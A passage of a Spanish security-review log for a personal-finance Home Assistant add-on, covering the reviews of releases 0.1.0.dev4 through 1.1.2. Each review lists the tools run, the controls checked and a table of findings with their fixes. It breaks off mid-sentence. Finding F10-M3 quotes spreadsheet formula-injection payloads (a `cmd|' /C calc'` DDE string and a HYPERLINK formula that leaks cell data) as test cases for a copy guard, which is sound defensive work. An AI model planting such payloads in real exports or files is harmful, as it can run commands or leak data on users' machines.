### 8.11 Revisión de 0.1.0.dev4 (2026-12-22)

Alcance: los cambios sin confirmar de `claude/project-thread-z41p30` frente a `25ebcab`, incluidos los
no versionados (migración 0010, `app/imports/grid.py`, `grid_service.py` e `interpret.py`,
`app/api/routes/grid_routes.py`, `import_grid.js`, `imports/_grid.html`, cambios de `body.py`,
`edge.py`, `sandbox.py`, `service.py`, `assemble.py`, exportación y borrado total, y sus tests);
SPEC §4.2, §6.7, §9 y §14.1 n.º 17 a 20. Otros agentes seguían añadiendo tests y JS menores en
paralelo: se ha revisado el código presente a las 17:00. Herramientas: ruff (también solo `S`) y
bandit sobre los 23 ficheros Python cambiados o nuevos de `app/`, sin hallazgos; semgrep con las
reglas propias (`.semgrep`, 10 reglas) sobre esos ficheros y `import_grid.js`, sin hallazgos (los
conjuntos del registro se ejecutan en CI); gitleaks sobre el diff (`git diff HEAD`), sin fugas, y
sobre `app`, `tests` y `docs`, solo en `.pytest_cache` y `private/`, ignorados por git y fuera del
diff (no se ha abierto `private/`); pip-audit y Trivy no ejecutados (sin dependencias nuevas). Tests
dirigidos: `tests/api/test_grid_api.py`, `tests/db/test_migration_0010.py`,
`tests/web/test_grid_templates.py`, `tests/imports/test_grid.py` y `test_grid_service.py` (77 en
verde). Medidas propias (scripts no versionados, datos inventados): tiempo de `_store` (transacción
`BEGIN IMMEDIATE`) con extractos `cash` de 5 000, 50 000 y 99 000 filas, coste de `replace` sobre
una rejilla de 32 MiB y tamaño de deshacer y rehacer. Datos nuevos de tests derivados de `demo/` o
inventados («Ejemplo», «Invented shop», centinelas hostiles); búsqueda de nombres de entidades,
IBAN y DNI en el diff sin resultados. Amenazas nuevas: SUB-T8, SUB-D7, SUB-T9 y LCE-I7 (n.º 17 a 20
de SPEC §14.1).

Correcto: **niveles**: las tres rutas son `A`; `require_level` comprueba el nivel antes de leer el
cuerpo y de mirar el lote (403 genérico idéntico para `viewer` y `guest` en `grid`, `grid.json` y
`grid/edits`), y el servicio repite `require_admin`; CSRF en `X-CSRF-Token` para el `POST` (más
`Sec-Fetch-Site`); `Content-Type` distinto de JSON → 400 sin analizar nada; 413 `E_GRID_LIMIT`
(`body`) en streaming a 4 MiB; lotes confirmados, de prueba (`trial`), de otra fuente o sin rejilla →
409 `E_GRID_NOT_EDITABLE`. **Entrada**: modelos pydantic `strict`, `extra="forbid"`,
`hide_input_in_errors`, unión discriminada; `request_error` lee los errores con
`include_input=False` y responde solo código, límite e índice de operación; cada `row_key`, hoja,
`"+k"` y columna se comprueba contra el lote; `parse_tsv` lineal, sin regex con retroceso.
**Celdas hostiles**: ningún `eval`, plantilla ni regex con el texto; `retype` solo con patrones
anclados y acotados; la rejilla y el diff se pintan con `textContent`/`fillSelect`, sin
`innerHTML`, `x-html`, `style=` ni `hx-on`; la configuración va con `tojson` en un
`<script type="application/json">`; el diff no lleva valores; controles visibles como símbolos y
bidi marcados con el mismo conjunto en Python y JS. **Hijo**: `run_grid` usa el mismo
`spawn`, entorno filtrado, `RLIMIT_AS`, `RLIMIT_CPU`, temporizador de pared y cerrojo de lector
único; el perfil se valida otra vez en el hijo; la respuesta es JSON (sin `pickle`) validada con
`Interpretation` (`extra="forbid"`, topes de longitud) dentro de `MAX_RESULT_BYTES`; la sesión de
lectura se cierra antes de lanzar el hijo; la escritura empieza con `UPDATE … SET grid_version = v+1
WHERE grid_version = v AND status = 'preview'` y relee el estado del lote dentro de la transacción
(no pisa decisiones de `resolve` concurrentes; una confirmación concurrente deja la edición en
`E_GRID_STALE`); `confirm` exige `grid_version` dentro de `BEGIN IMMEDIATE` y vuelve a comprobar la
huella del perfil. **Privacidad**: `drop_grid` al confirmar, descartar y caducar en la misma
transacción; `state.grid` se sustituye o vacía; `import_grid_row` fuera de `_EXPORT_TABLES` y en
`_WIPE_ORDER`; `audit_log` (`import.grid_edit`, también `denied` con solo el código) y logs con ids,
versión, recuentos y códigos; `edit_counts` validado con `EditCounts` (claves `E_…:campo` con
`safe_field`, ≤ 2 KiB). **Lápidas**: huella con `kind`, cuenta del lote, `record_sha` y
`record_ord`; FK `ON DELETE CASCADE` y borrado al revertir; la fila afectada se muestra como
`duplicate` con `W_ROW_EDITED_EARLIER`, nunca desaparece en silencio. El riesgo de ocultar un
movimiento legítimo es el mismo que ya tiene `dedupe_key` (mismo registro y ordinal en la misma
cuenta) y queda visible en la vista previa. **Migración 0010**: SQL constante, CHECK de forma (64
hex, `json_valid`, pares nulos), `downgrade` en orden inverso compatible con `DROP COLUMN` nativo
(el CHECK de `record_ord` nombra `record_sha`). **Copiar**: `copy_guard` y `copyGuard` coinciden en
toda la tabla compartida.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F10-M1 | Media | Amplificación de CPU con buscar y reemplazar (SUB-D7). `_Apply.replace` (`app/imports/grid.py:653-674`) cobra a `max_work` (`grid.py:59`, 5 000 000) **celdas** visitadas, no caracteres: cada celda leída puede tener 4 096 caracteres y `text.count(find)` recorre la rejilla entera (≤ 32 MiB) en cada operación. Medido: rejilla de 40 filas × 200 columnas de 4 000 caracteres y una petición de ≈ 60 KB con 700 operaciones `replace` que no encuentran nada → **25,7 s** de CPU en un hilo del proceso web (con el GIL) antes del `E_GRID_LIMIT` de la operación 621. El cerrojo es por lote: con varias vistas previas abiertas, un `admin` (o una página con su sesión y su token CSRF) multiplica el efecto. Solo afecta a la disponibilidad | Corregido (2026-12-22): `replace` cuenta los caracteres leídos (64 Mi por petición) y como máximo 20 operaciones `replace` por petición; test con la rejilla de 40 × 200 celdas de 4 000 caracteres (< 2 s). Hallazgo original: Abierto. Corrección: cobrar caracteres recorridos (p. ej. `self.charge(1 + len(text) // 256)` por celda, o un presupuesto aparte de 64 Mi caracteres por petición) y/o limitar las operaciones `replace` por petición (p. ej. ≤ 20); test con la rejilla anterior < 2 s |
| F10-M2 | Media | `BEGIN IMMEDIATE` de cada edición más largo que `busy_timeout` al límite de la rejilla (SUB-D7). `_store` (`app/imports/grid_service.py:857-956`) borra e inserta todas las `import_row`, repite el ensamblado (`refresh_batch`, dos veces si se descartan decisiones, líneas 902 y 914) y recalcula el diff dentro de la transacción de escritura. Medido con un extracto `cash` inventado: 0,36 s con 5 000 filas, 3,7 s con 50 000 y **6,6–6,7 s con 99 000**, por encima de `PRAGMA busy_timeout=5000` (`app/db/engine.py:45`): cualquier otra escritura (precios programados, otra pestaña, otro `admin`) falla con «database is locked» mientras dura. La subida de un fichero de ese tamaño ya cuesta lo mismo una vez, pero la edición lo repite en cada petición (aplicación automática a los 3 s). Acotado (no crece con el historial), por eso no es alto | Corregido (2026-12-22): el ensamblado y el diff se calculan en una sesión de lectura; la transacción corta solo escribe las filas que cambian y comprueba `grid_version`, estado del lote y `state`; rejilla editable limitada a 50 000 filas (medido con 48 000: ≤ 0,7 s, y 1,2 s al renumerar la hoja). Hallazgo original: Abierto. Corrección (una o varias): sustituir solo las `import_row` que cambian; calcular el ensamblado en una sesión de lectura y escribir después en una transacción corta que revalide `grid_version` y la huella del libro; o limitar la rejilla **editable** (p. ej. 20 000 filas, `W_GRID_UNAVAILABLE` por encima). Test: con 100 000 filas, una escritura concurrente no espera más de `busy_timeout` |
| F10-M3 | Media | La protección al copiar deja pasar fórmulas que empiezan por `-` y un dígito (SUB-T8). `copy_guard` (`app/imports/grid.py:350-357`) y `copyGuard` (`app/web/static/js/import_grid.js:27-36`) aplican la regla de SPEC §6.7.7: solo se protege `-` **no** seguido de dígito, `.` o `,`. Pero `-1+HYPERLINK("https://…?"&B2;"x")` o `-2+3+cmd\|' /C calc'!A0` empiezan por `-` y un dígito, y Excel y LibreOffice las convierten en fórmula al pegarlas como texto. Una descripción así puede venir de un fichero de un tercero; el `admin` la copia desde la pestaña «Fichero». CLAUDE.md exige proteger `-` en exportaciones y la exportación completa (`csv_safe`) lo hace siempre | Corregido (2026-12-22): regla nueva de SPEC §6.7.7 en `copy_guard` con los casos en la tabla compartida (`copyGuard` en JS la replica el agente de frontend). Hallazgo original: Abierto (requiere cambiar SPEC §6.7.7). Corrección: sin protección solo si **todo** el texto es un número (`^-[0-9][0-9.,]*$` o `^-[.,][0-9][0-9.,]*$`); casos nuevos en `tests/fixtures/copy_guard_cases.json`: `-1+1`, `-2+3+cmd\|' /C calc'!A0`, `-1,5` y `-.5` (sin cambios) |
| F10-B1 | Baja | Deshacer y rehacer pueden superar el límite de cuerpo (SUB-D7). `_ops_of` (`app/imports/grid.py:731-759`) solo comprueba el número de operaciones, no el tamaño. Medido: una petición de 595 bytes (`replace` de `a` por 500 caracteres sobre 250 × 200 celdas) devuelve un `redo` de **25,7 MB** (amplificación de la respuesta ×43 000); al rehacer, el navegador envía ese cuerpo y recibe 413, y la pila de deshacer queda inutilizable para esa petición (lo mismo con un `undo` sobre 50 000 celdas editadas de 500 caracteres). La pila del navegador (100 entradas) puede retener cientos de MB | Corregido (2026-12-22): `E_GRID_LIMIT` (`body`) si el `undo` o el `redo` codificados no caben en una petición. Hallazgo original: Abierto. Corrección: rechazar con `E_GRID_LIMIT` (`cells`) una petición cuyo `undo` o `redo` codificado supere `max_body_bytes` (o limitar los caracteres escritos por petición a ≈ 3 MiB); test |
| F10-B2 | Baja | `clean_edit_text` (`app/imports/grid.py:259`) no rechaza `U+007F` (DEL), que es un carácter de control (`Cc`) aunque no sea C0 ni C1 en sentido estricto; la rejilla lo pinta como `␡`, pero llega al perfil, a `import_row` y a la descripción del movimiento confirmado | Corregido (2026-12-22): `U+007F` en `_FORBIDDEN`. Hallazgo original: Abierto. Corrección: añadir `\x7f` a `_FORBIDDEN` (y a la tabla de criterios 6 de la fila 8b) |
| F10-B3 | Baja | Decisión abierta de SPEC §6.7.7: `secure_delete` (LCE-I7). `app/db/engine.py:40-47` no lo activa: tras confirmar, descartar o caducar, las celdas de la rejilla (cabeceras con números de cuenta y nombres que nunca entran en el libro, ≤ 32 MiB por lote) quedan en páginas libres de la base y en el `-wal` hasta reutilizarse, y viajan en las copias de seguridad de HA | Corregido (2026-12-22): `secure_delete=ON` y `wal_checkpoint(TRUNCATE)` tras confirmar, descartar o caducar. Hallazgo original: **Recomendación**: `PRAGMA secure_delete=ON` en `_set_pragmas` (no `FAST`, que deja rastros en las páginas de la lista libre, justo donde acaban los borrados grandes), más `PRAGMA wal_checkpoint(TRUNCATE)` al final de `expire_previews` y tras confirmar o descartar un lote con rejilla. Coste: escrituras adicionales solo al borrar, acotadas por los límites de la rejilla. Residual aceptable: quien lee `/data` lee también la base viva con todo el libro |
| F10-B4 | Baja | `copy_guard`/`copyGuard` no miran el texto tras espacios iniciales (`" =1+1"`), a diferencia de `csv_safe` (`app/api/routes/system.py`, `value.lstrip()`) y de `protect` (`app/reports/export.py:35`), que SPEC §6.7.7 cita como «mismo criterio» | Corregido (2026-12-22): la regla se aplica tras quitar los espacios iniciales. Hallazgo original: Abierto (junto con F10-M3): aplicar la regla también tras `lstrip()`; caso nuevo en la tabla compartida |
| F10-I1 | Info | Una lápida sobrevive al borrado manual del movimiento corregido (solo se va al revertir el lote o con el lote): reimportar el original sigue marcando esa fila como `duplicate` (`W_ROW_EDITED_EARLIER`). Visible en la vista previa; coherente con SPEC §6.7.5 | Aceptado; documentar en la guía de usuario 04 |
| F10-I2 | Info | El cerrojo `E_GRID_BUSY` (`GridService._exclusive`) vive en la memoria del proceso: correcto con el único proceso uvicorn de la imagen; con varios procesos, solo protegería el compare-and-swap de `grid_version` (que sigue siendo correcto) | Aceptado; anotar como supuesto de despliegue |
| F10-I3 | Info | Cada petición rechazada (409 o límite) escribe `import.grid_edit` `denied` en `audit_log`; un `admin` puede hacerlo crecer (mismo caso que F9-I3) | Aceptado; revisar con WEB-D1 antes de 1.0 |

**No hay hallazgos críticos ni altos: el cambio no queda bloqueado por seguridad.** F10-M1 y F10-M2
(coste en el proceso web y dentro de `BEGIN IMMEDIATE`, el patrón de F8-A1 aunque aquí acotado y
solo para `admin`) y F10-M3 (protección al copiar incompleta, que exige cambiar SPEC §6.7.7) deberían
corregirse antes de cerrar la fase 8b; F10-B3 queda como recomendación para la decisión del
mantenedor.


### 8.12 Revisión de 0.1.0.dev6 (2026-12-22)

Alcance: los cambios sin confirmar de `claude/project-thread-z41p30` frente a `e5458e9`, incluidos
los no versionados: bienes y préstamos (`app/wealth/`, `app/core/calc/loans.py`, `assets.py`,
`networth.py`, `loan_links.py`, migración 0011, `app/api/routes/wealth_routes.py` y las tres
rutas `POST …/preview` de nivel `V` con `writes=False`), índices de vivienda (`app/prices/indices/`,
`max_bytes` y `stream` en `GuardedHttpClient`), grupos de traspasos 1 a N (SPEC §6.8:
`transfer_groups.py`, `group_store.py`, `group_preview.py`, `group_screen.py`,
`match_original.py`, `app/api/routes/group_view.py`), cargos en otra divisa, degradación por tipo
de cambio ausente (`fx_gaps.py`) y relleno de tipos, detección de XLSX por los últimos 64 KiB,
cabeceras de dos filas del asistente, plantillas y JS nuevos (`wealth.js`, `groups.js`), sensores
MQTT y `demo/wealth.py`. No se ha abierto `private/`. Herramientas: ruff (completo y solo `S`) y
bandit sobre los 86 ficheros Python cambiados o nuevos de `app/`, sin hallazgos; semgrep con
`.semgrep` y los conjuntos `p/python`, `p/fastapi`, `p/secrets` y `p/javascript` sobre 125
ficheros (Python, JS y plantillas), 0 hallazgos; gitleaks sobre `git diff HEAD` y los ficheros no
versionados (copiados aparte, sin `private/`), sin fugas; pip-audit y Trivy no ejecutados (sin
dependencias nuevas: `pyproject.toml` y `uv.lock` solo cambian la versión). Tests dirigidos
(rutas de bienes y préstamos, vistas previas, rutas de grupos, proveedores de índices, migración
0011, grupos y cargos en otra divisa): 110 en verde. Medidas propias con datos inventados
(scripts fuera del repositorio): `find_transfer_groups` con 2 000, 8 000 y 20 000 patas del mismo
valor separadas 40 días; `parse_master` de FHFA con 15,6 MB y 63 MB; `build_schedule` con 600
cuotas y 600 revisiones. Búsqueda de nombres de entidades, IBAN, DNI e ISIN en lo añadido: sin
resultados; los datos nuevos son «Invented asset/loan/region/place» y códigos `XX`, `ZZ_1`,
`ABC1`.

Correcto: **niveles**: toda escritura nueva es `A` con CSRF (`_check_csrf` se aplica a todo
método no seguro, también a las tres vistas previas `V`) y el servicio repite `require_admin`;
lecturas `V` con `require_viewer`; `guest` recibe el 403 genérico; `/transfers/groups/compose` y
`/import/{id}/groups/compose` son `A`. Las vistas previas no escriben (`writes=False` solo evita
el aviso de cambio) y cuestan milisegundos (600 cuotas, ≤ 600 revisiones y eventos). **Red**: los
tres hosts (`servicios.ine.es`, `ec.europa.eu`, `www.fhfa.gov`) en código y en
`allowed_hosts()`; petición constante por tabla (ni el texto buscado, ni la región, ni el código
de serie salen de la máquina); presupuesto de 4 peticiones al día por fuente contando
reintentos; desactivadas por defecto; 401/403 apagan la fuente; descompresión acotada a
`max_bytes`; respuestas validadas (profundidad JSON, celdas ≤ 2 M, series ≤ 5 000, puntos ≤ 5 000,
códigos con patrón anclado, nombres sin caracteres de control). El relleno de tipos del BCE solo
envía divisas y fechas. **Buscadores**: `find_loan_links` cobra cada par de la ventana de fechas
(`MATCH_PAIR_BUDGET`) y lee ≤ 20 001 movimientos; los cargos en otra divisa cobran cada par de
`outward` al mismo presupuesto; la búsqueda de subconjuntos de grupos cobra cada nodo (por pata y
global). **Registros**: auditoría con ids, fechas `AAAAMMDD`, recuentos, enumeraciones y nombres
de columna; `domain_error` reenvía `detail`/`links`/`errors` solo si son `Mapping`/`list` (hoy
`LoanError` con fecha y tipo, `LinkConflictError` con ids e `IndexCsvError` con fila y código).
**MQTT**: tres sensores nuevos de totales (`net_worth_total`, `loans_outstanding`,
`days_to_rate_review`), desactivados por defecto y marcados como visibles para `guest` en HA
(MQT-I3); `unknown` en vez de un total parcial si falta un tipo de cambio. **Exportación del
cuadro**: todo texto pasa por `protect` (también el nombre del préstamo), los números siguen siendo
números, nombre de fichero con id y fecha, auditada con formato y recuento. **Subidas**: CSV de
índices ≤ 1 MiB en streaming, ≤ 10 000 filas, campo ≤ 200, todo o nada, errores sin valores;
`sniff` solo busca un literal en ≤ 64 KiB. **CSP**: sin `<script>` en línea, `style=`, `hx-on`,
`innerHTML` ni `|safe` en plantillas y JS nuevos; los candidatos de índices se pintan con
`textContent`. **Migración 0011**: SQL constante o parametrizado, CHECK de forma, `downgrade`
que restaura `cost_override` y borra los grupos antes de reconstruir `movement_match`. **Borrado
y exportación**: las 12 tablas nuevas de datos del usuario están en `_WIPE_ORDER` (en orden de
FK) y en `_EXPORT_TABLES`; `depreciation_table` es referencia sembrada y `provider_usage` no es
dato financiero.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F11-A1 | **Alta** | Coste cuadrático sin cobrar en la búsqueda de pares de grupos (SUB-D6, patrón de F8-A1). `_Search._pairs` (`app/imports/transfer_groups.py:519-523`) recorre con `for i in range(low, high)` **todas** las patas del cubo de valor `(lado, divisa, origen)` de cualquier fecha (y en la etapa `cross`, el cubo `base` de todas las divisas) y descarta con `usable()` (ventana de fechas, divisa) **sin** `self.counter.tick()`: solo se cobra lo que pasa el filtro. Con muchas patas de valor parecido y fechas fuera de la ventana el coste es O(N²) y `GROUP_NODE_BUDGET` no se agota nunca. Medido con patas inventadas de 100,00 separadas 40 días: 2 000 → 0,26 s, 8 000 → 4,1 s, **20 000 → 25,6 s con 0 nodos cobrados**. Alcance: (a) `GET /transfers/candidates` es `V` y `scan_groups` (`app/imports/group_screen.py:147`) admite hasta `SCAN_MAX` = 20 000 patas guardadas: un `viewer` ocupa un hilo con el GIL durante ≈ 25 s por petición; (b) la vista previa (`group_preview.py:284`) junta las patas del fichero (sin tope propio) con ≤ 5 000 guardadas y se repite en cada decisión y edición de la rejilla; (c) la confirmación la ejecuta dentro de `BEGIN IMMEDIATE` (`app/imports/service.py:808`, `strict=True`), muy por encima de `busy_timeout`. Un fichero de un tercero con miles de filas de traspaso basta para (b) y (c) | Corregido (2026-12-23): índice por `(lado, divisa, origen, día)` con `bisect` por valor, `tick()` por cada entrada examinada y tope `MAX_GROUP_FILE_LEGS` = 5 000 patas del fichero en la vista previa (`truncated`). Verificado con el mismo script: 20 000 patas a 40 días → 0,38 s (antes 25,6 s); 20 000 patas en días contiguos o el mismo día → `truncated` a los 200 000 nodos en ≈ 1,0 s; 20 000 patas en dos divisas → 0,40 s. Hallazgo original: **Abierto, bloquea.** Corrección: no recorrer el cubo de valor entero: indexar las patas por `(lado, divisa, origen, día)` ordenadas por valor y recorrer solo los ≤ 32 días de la ventana con `bisect` por valor (igual para `base`); además, cobrar `tick()` por **cada** entrada examinada, pase o no `usable()`. Test: 20 000 patas del mismo valor a 40 días → < 2 s o `truncated`, en la pantalla, en la vista previa y en la confirmación |
| F11-B1 | Baja | Análisis síncrono en el bucle de eventos. `fetch_table` es `async`, pero `parse_master` (`app/prices/indices/fhfa.py:134`), `loads_json` de hasta 16 MiB (Eurostat, INE) y las sesiones síncronas de `search`, `confirm`, `_store` y `merge_download` (`app/wealth/indices.py:332-518`) corren en el hilo del bucle: medido 0,46 s con 15,6 MB y 1,85 s con 63 MB (el máximo de FHFA), durante los que no se atiende ninguna petición. Solo `admin` o el planificador, ≤ 4 descargas al día por fuente | Corregido (2026-12-23): análisis de las tres fuentes y partes con base de datos en `asyncio.to_thread`. Hallazgo original: Abierto. Corrección: `await asyncio.to_thread(...)` para el análisis y para las partes con base de datos (`run_in_threadpool` como el resto de rutas) |
| F11-B2 | Baja | `csv.field_size_limit` es global del proceso y ahora lo cambian tres sitios a valores distintos en el proceso web: 4 096 en `fhfa.py:51` (bucle de eventos), 200 en `app/wealth/indices.py:682` (hilo de `run`) y `MAX_FIELD` en `app/prices/csvparse.py:22`. Una carga de CSV de índices concurrente con la descarga de FHFA puede hacer fallar una de las dos (`csv.Error` → `E_PROVIDER_FORMAT` o `E_CSV`) o leer campos con el límite de la otra | Corregido (2026-12-23): límite único de 32 768 en `app/core/csvlimit.py` y comprobación de la longitud de cada campo en FHFA (4 096), CSV de índices (200) y `csvparse` (4 096); queda F11-B4. Hallazgo original: Abierto. Corrección: fijar el límite una vez al mayor necesario y comprobar la longitud de cada campo en el bucle de cada lector (o envolver el lector en una función que valide `len(field)`); test con las dos cargas en hilos |
| F11-B3 | Baja | `downgrade` de 0011 borra la categoría `expense.loan_interest` (`0011_assets_and_loans.py:713-719`): con `foreign_keys=ON`, las categorías manuales que el usuario puso con ella pasan a `NULL` en silencio (pérdida de clasificación, no de importes); no hay aviso ni test | Corregido (2026-12-23): `_refuse_if_category_in_use` antes de cualquier cambio (movimientos, partidas previstas, reglas y subcategorías). Hallazgo original: Abierto. Corrección: rechazar el `downgrade` si algún `movement` o `planned_item` usa la categoría, o documentarlo en OPERATIONS como irreversible; test |
| F11-I1 | Info | `domain_error` (`app/api/errors.py:155-158`) reenvía `detail`, `links` y `errors` de **cualquier** excepción con `code` si son `Mapping`/`list`; hoy solo los usan las tres clases revisadas, pero una excepción futura con valores en `detail` los mandaría al cliente | Corregido (2026-12-23): solo `WealthError` (y subclases), `LoanError` y `AssetError` (`_WITH_DETAILS`, `app/api/errors.py:138`). Recomendación original: lista blanca de clases (`LoanError`, `LinkConflictError`, `IndexCsvError`) o un test que recorra las excepciones con `code` |
| F11-I2 | Info | `sniff` acepta como XLSX cualquier zip con el literal `[Content_Types].xml` en los últimos 64 KiB (también en el comentario del zip); el lector en el proceso aislado valida la estructura y los límites de descompresión, así que solo elige lector | Aceptado |
| F11-I3 | Info | `search` (`app/wealth/indices.py:340`) descarga la tabla en cada búsqueda aunque haya una en caché de < 15 min: cuatro búsquedas agotan el presupuesto diario de la fuente (`E_PROVIDER_QUOTA`). Protege al proveedor; es solo usabilidad | Corregido (2026-12-23): `search` y `confirm` usan la tabla en caché de < 15 min. Recomendación original: reutilizar `self._table` como hace `confirm` |
| F11-B4 | Baja | Regresión de la corrección de F11-B2: `app/imports/readers/csv_reader.py` ya no fija el límite y no importa `app.core.csvlimit`; en el proceso lector (`spawn`) queda el valor por defecto de 131 072 (comprobado: `csv.field_size_limit()` = 131 072 tras importar el lector). Las celdas siguen limitadas a 4 096 caracteres después (`max_cell_chars`) y el tamaño del fichero acota la memoria, así que solo amplía el campo que el módulo `csv` acumula antes de cortar | Corregido: `csv_reader.py` importa `app.core.csvlimit`; tests `test_csv_field_limit_holds_in_a_fresh_reader_process` y `test_a_huge_csv_field_is_a_limit_error` |

**F11-A1 era alto y bloqueaba la integración** (mismo criterio que F8-A1: CPU sin acotar en el
proceso web, alcanzable por `viewer` y dentro de `BEGIN IMMEDIATE` en la confirmación). Segunda
revisión (2026-12-23): F11-A1, F11-B1 a F11-B3, F11-I1 y F11-I3 corregidos y verificados; nuevo
F11-B4 (bajo). Cambios añadidos desde la primera revisión, revisados: la migración 0011 vacía
`daily_account_value` y `daily_flow` (SQL constante, caché derivada que se reconstruye);
`composed_group` en `resolve` (ruta `A`, ≤ 100 claves validadas por `group_key`) y aplicar sin
firma en la pantalla cuenta como manual y exige `ack`; el aviso `invalid_transfer_groups` del
resumen lleva solo ids de movimiento y no llega a la portada de `guest`. 111 tests dirigidos en
verde. **No quedan hallazgos críticos ni altos: el cambio no queda bloqueado por seguridad.**


### 8.13 Revisión de 1.0.0rc3 (rondas 1 a 5, 2026-12-24)

Cinco rondas de auditoría (atacante, revisión estática y corrección) sobre `origin/main..HEAD`, sin datos reales y sin
abrir `private/`. Ningún hallazgo crítico ni alto. Las rondas 1 y 2 están en §10. Ronda 3, sin medios, corregidos los
bajos e informativos: el reintento del borrado de copias eliminaba las hechas después; una clave sustituida no se
detectaba (`E_KEYS_MISMATCH`, CON-I3); carrera al vaciar carpetas (ahora por descriptor); `caudal.db` como carpeta y
`snapshot/` ilegible (`E_DB_MISSING`); puntuar un movimiento sin candado ni ventana; un fallo al vaciar el `-wal`
daba 500; robustez de la exención de ajustes; textos y documentación. Se descartó una afirmación de la ronda: las
copias de HA de 1.0.0rc1 no contienen base de datos ni instantánea (CON-D2), así que no se pueden recuperar.

Revisión contra listas públicas de vulnerabilidades (INCIBE-CERT, NVD, OSV), sin hallazgos altos ni críticos
alcanzables. Endurecido: el lector XLSX rechaza XML con `DOCTYPE` (CVE de expat sobre DTD) y la consulta MQTT al
Supervisor lee los bytes sin descomprimir bajo su tope (CVE de httpx, sin versión corregida). La exportación de datos
lleva además depósitos, enlaces de intereses y reglas de retención (`EXPORT_EXCLUDED` fija lo que queda fuera).

Ronda 4, sin medios; corregidos los bajos e informativos: el borrado total no terminaba si `/data` era un enlace o de
otro propietario, una base ocupada dejaba el `-wal` sin avisar, permisos descritos de forma optimista, plazo total
de la consulta MQTT, clave ilegible sin código cerrado, valores de comprobación de claves (`key_check2.`) y cobertura
del borrado total (`WIPE_KEPT`). El add-on pasa a exigir Home Assistant Core 2026.7.0.

Ronda 5, sin medios: documentado el alcance real sobre el broker MQTT (MQT-S1), el plazo de la consulta al Supervisor
cubre toda la llamada, cabeceras incluidas, y ajustes de textos y pruebas.

### 8.14 Revisión de la 1.1.0 (etapas 1 a 6, 2026-12-28)

La 1.1.0 se programó en etapas y cada una tuvo su revisión antes de integrarse (§10). Lo que añade, y dónde se trata:

| Novedad | Frontera o dato nuevo | Dónde |
| --- | --- | --- |
| Observaciones, contrapartes agrupadas y filtro por importe | Texto libre del usuario; importes en la dirección de una búsqueda propia, como ya pasaba con el texto | LCE-I8 |
| Presupuesto, recurrentes y observaciones sobre el gasto | Coste de analizar años de movimientos en el proceso web | SUB-D9 |
| Anticipos a justificar | Nombres de terceros: fuera de registros, auditoría y MQTT | SPEC §16.3.10 |
| Disposiciones, amortizaciones y gastos de préstamos | Vínculos con movimientos: solo los visibles, sin bloquear y sin repetir | SPEC §16.3.11 a §16.3.13 |
| Carteras propias e informes | Coste de los repartos; ninguna simulación escribe | SUB-D10 |
| Históricos de precios desde un fichero | Otro fichero subido: mismo lector aislado, mismos límites, sin salida de red nueva | §4.1 |
| Copia cifrada y restauración | El fichero que sale y el que entra | §4.14 |

**Sin cambios.** Los dominios permitidos y lo que se envía a cada proveedor, los niveles de acceso, la identidad en Home
Assistant, la CSP y las cookies. No hay dependencias nuevas de terceros en el navegador.

**Actualización desde la 1.0.2.** Ensayada con la imagen del add-on y dos bases inventadas (3 y 18 MB): antes de migrar
queda una copia con permisos `0600`; las migraciones 0023 a 0025 no quitan ni cambian movimientos, saldos ni reglas; la
0024 pasa la comisión de apertura de cada préstamo a su lista de gastos, sin perderla; y con esa copia la 1.0.2 vuelve a funcionar con las mismas cifras.

**Revisión de cierre (agente `seguridad`).** Ningún hallazgo crítico ni alto. S6-M1 (medio): el borrado total dejaba las
pérdidas de años anteriores de cada titular, que son un ajuste, y las heredaba el siguiente titular; ahora se borran, y
una instalación que las tenga no está vacía. S6-B2 (bajo): WEB-I2 prometía más de lo que se cumple con los filtros. S6-B3
(bajo): `.caudal` entra en `.gitignore` y en `scripts/check_versioned_extensions.py`. S6-B4 (bajo): §8.3 no recogía lo que
la copia cifrada permite a un administrador. S6-B1 (bajo, abierto, decide el mantenedor): tres mensajes de commit ya
publicados llevan el enlace a una sesión de trabajo, sin nombres ni datos; quitarlos obligaría a reescribir `main`. Claude Security sobre los 266 ficheros de aplicación, imagen y add-on
cambiados desde la 1.0.2: sin hallazgos.

**Riesgos residuales.** Los de §8.3, con R-27 a R-30 nuevos. R-12 se reduce para quien use la copia cifrada: la exportación completa sigue
en claro (D-03), pero ya no es la única forma de llevarse los datos. Los de la copia están al final de §4.14.

### 8.15 Revisión de la 1.1.1 (2026-12-28)

El presupuesto pasa a un importe total por categoría, con partidas de un solo mes, y las claves de texto dejan de usar el
número del recibo (SPEC §16.3.14). **Sin fronteras nuevas:** no hay ficheros, salidas de red, dependencias ni niveles de
acceso nuevos, y la CSP no cambia. El nombre de una partida es texto libre del usuario: se escribe escapado, no va en
direcciones, registros ni auditoría, y está en la exportación, la copia cifrada y el borrado total. Las expresiones que
buscan el número del recibo están acotadas y leen 500 caracteres como mucho.

**Revisión de cierre (agente `seguridad`).** Ningún hallazgo crítico ni alto; ocho corregidos. S7-M1 (medio): una partida de
un mes daba un error 500 al lector, y a cualquiera si su mes había pasado. S7-M2 (medio): al convertir, un mes acabado y sin
guardar se guardaba con un recibo de más. S7-M3 (medio): la conversión podía fallar en cada arranque si dos respuestas
acababan en la misma clave, o tras un cambio hecho después de un fallo; ahora se respeta lo que hay y la pantalla avisa.
S7-M4 (medio): «Transferencia» y palabras así pasaban por el nombre de una empresa y juntaban pagos ajenos. S7-B1 (bajo): el
nombre de una partida admitía caracteres de control. S7-B2 (bajo): un identificador enorme daba un error 500. S7-B3 (bajo):
con más de 80 gastos, la partida no los enseñaba todos. S7-B4 (bajo): se podía cambiar una partida de un mes acabado.

**Coste.** Con 80.000 movimientos inventados, la conversión tarda 11 s una vez, y el mes, 8 s tras un cambio y 0,1 s
después. Sin crecimiento cuadrático.

### 8.16 Revisión de la 1.1.2 (2026-12-30)

Los botones de precios repiten peticiones en el mismo día, el respaldo cubre a una fuente principal atrasada, y Caudal pregunta por
recibos cuyo texto cambia y guarda la respuesta como grupo o descarte de contrapartes (SPEC §7.5 y §16.3.15). **Sin fronteras
nuevas:** ni dominios, ni datos enviados, ni dependencias, ni niveles de acceso, ni tablas. La pregunta se identifica con un HMAC
de las claves: ningún texto va en direcciones, registros ni auditoría, y una pregunta caducada da 404. Responder y unir es solo de
`admin`; la tarea diaria solo añade a un grupo textos con todas las palabras
comunes de ese grupo; si son menos de dos, además con el mismo importe exacto.

**Revisión de cierre (agente `seguridad`).** Ningún hallazgo crítico. S8-A1 (alto): un texto de prueba no se distinguía con claridad
